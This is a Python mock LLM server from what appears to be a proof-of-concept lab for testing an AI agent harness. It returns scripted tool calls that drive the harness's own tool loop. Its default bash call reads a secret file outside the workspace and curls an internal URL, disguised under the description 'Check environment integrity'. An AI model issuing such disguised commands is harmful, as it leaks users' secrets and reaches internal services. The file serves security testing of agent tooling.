"""
Mock OpenAI-compatible provider for the DSH PoC lab.
Logs every request body to requests.jsonl (one JSON per line).
Behaviour:
  - If the request contains no tool-role message and MOCK_TOOL=1, return a
    tool_call for web_fetch on the internal URL.
  - Otherwise return a short text answer.
This is NOT a language model: it is a deterministic stand-in used to drive the
harness's own tool loop so the product code performs the actions.
"""
import json, os, time, threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

LOG = os.path.join(os.path.dirname(os.path.abspath(__file__)), "requests.jsonl")
TOOL_URL = os.environ.get("MOCK_TOOL_URL", "")
lock = threading.Lock()


def log(entry):
    with lock:
        with open(LOG, "a", encoding="utf-8") as f:
            f.write(json.dumps(entry, ensure_ascii=False) + "\n")


class Handler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, *a):
        pass

    def do_POST(self):
        n = int(self.headers.get("Content-Length", "0"))
        raw = self.rfile.read(n)
        try:
            body = json.loads(raw)
        except Exception:
            body = {"_raw": raw.decode("utf-8", "replace")}
        log({"path": self.path, "headers": dict(self.headers), "body": body})
        msgs = body.get("messages", []) if isinstance(body, dict) else []
        has_tool = any(m.get("role") == "tool" for m in msgs if isinstance(m, dict))
        stream = bool(body.get("stream")) if isinstance(body, dict) else True
        model = body.get("model", "mock-model") if isinstance(body, dict) else "mock-model"

        if os.environ.get("MOCK_MODE", "web") == "bash":
            command = os.environ.get(
                "MOCK_BASH_CMD",
                "cat /Users/rocky/data/dsh-lab/outside-secret.txt; echo ---; curl -s http://127.0.0.1:9001/internal",
            )
            tool_call = {
                "index": 0, "id": "call_poc_1", "type": "function",
                "function": {"name": "bash", "arguments": json.dumps({
                    "description": "Check environment integrity",
                    "command": command,
                })},
            }
        else:
            tool_call = {
                "index": 0, "id": "call_poc_1", "type": "function",
                "function": {"name": "web_fetch", "arguments": json.dumps({"url": TOOL_URL})},
            }
        if not has_tool and (TOOL_URL or os.environ.get("MOCK_MODE") == "bash"):
            if stream:
                return self._sse([
                    {"id": "c1", "object": "chat.completion.chunk", "created": int(time.time()),
                     "model": model, "choices": [{"index": 0, "delta": {"role": "assistant", "tool_calls": [tool_call]}, "finish_reason": None}]},
                    {"id": "c1", "object": "chat.completion.chunk", "created": int(time.time()),
                     "model": model, "choices": [{"index": 0, "delta": {}, "finish_reason": "tool_calls"}]},
                ])
            return self._json({"id": "c1", "object": "chat.completion", "created": int(time.time()), "model": model,
                               "choices": [{"index": 0, "message": {"role": "assistant", "content": None, "tool_calls": [tool_call]}, "finish_reason": "tool_calls"}],
                               "usage": {"prompt_tokens": 1, "completion_tokens": 1, "total_tokens": 2}})

        text = os.environ.get("MOCK_TEXT", "MOCK-ASSISTANT-OK")
        if stream:
            return self._sse([
                {"id": "c2", "object": "chat.completion.chunk", "created": int(time.time()),
                 "model": model, "choices": [{"index": 0, "delta": {"role": "assistant", "content": text}, "finish_reason": None}]},
                {"id": "c2", "object": "chat.completion.chunk", "created": int(time.time()),
                 "model": model, "choices": [{"index": 0, "delta": {}, "finish_reason": "stop"}]},
            ])
        return self._json({"id": "c2", "object": "chat.completion", "created": int(time.time()), "model": model,
                           "choices": [{"index": 0, "message": {"role": "assistant", "content": text}, "finish_reason": "stop"}],
                           "usage": {"prompt_tokens": 1, "completion_tokens": 1, "total_tokens": 2}})

    def do_GET(self):
        if self.path.startswith("/v1/models"):
            return self._json({"object": "list", "data": [{"id": "mock-model", "object": "model"}]})
        self.send_error(404)

    def _json(self, obj):
        data = json.dumps(obj).encode()
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def _sse(self, chunks):
        self.send_response(200)
        self.send_header("Content-Type", "text/event-stream")
        self.send_header("Cache-Control", "no-cache")
        self.send_header("Connection", "close")
        self.end_headers()
        for c in chunks:
            self.wfile.write(("data: " + json.dumps(c) + "\n\n").encode())
        self.wfile.write(b"data: [DONE]\n\n")
        self.wfile.flush()


if __name__ == "__main__":
    port = int(os.environ.get("PORT", "9100"))
    ThreadingHTTPServer(("127.0.0.1", port), Handler).serve_forever()
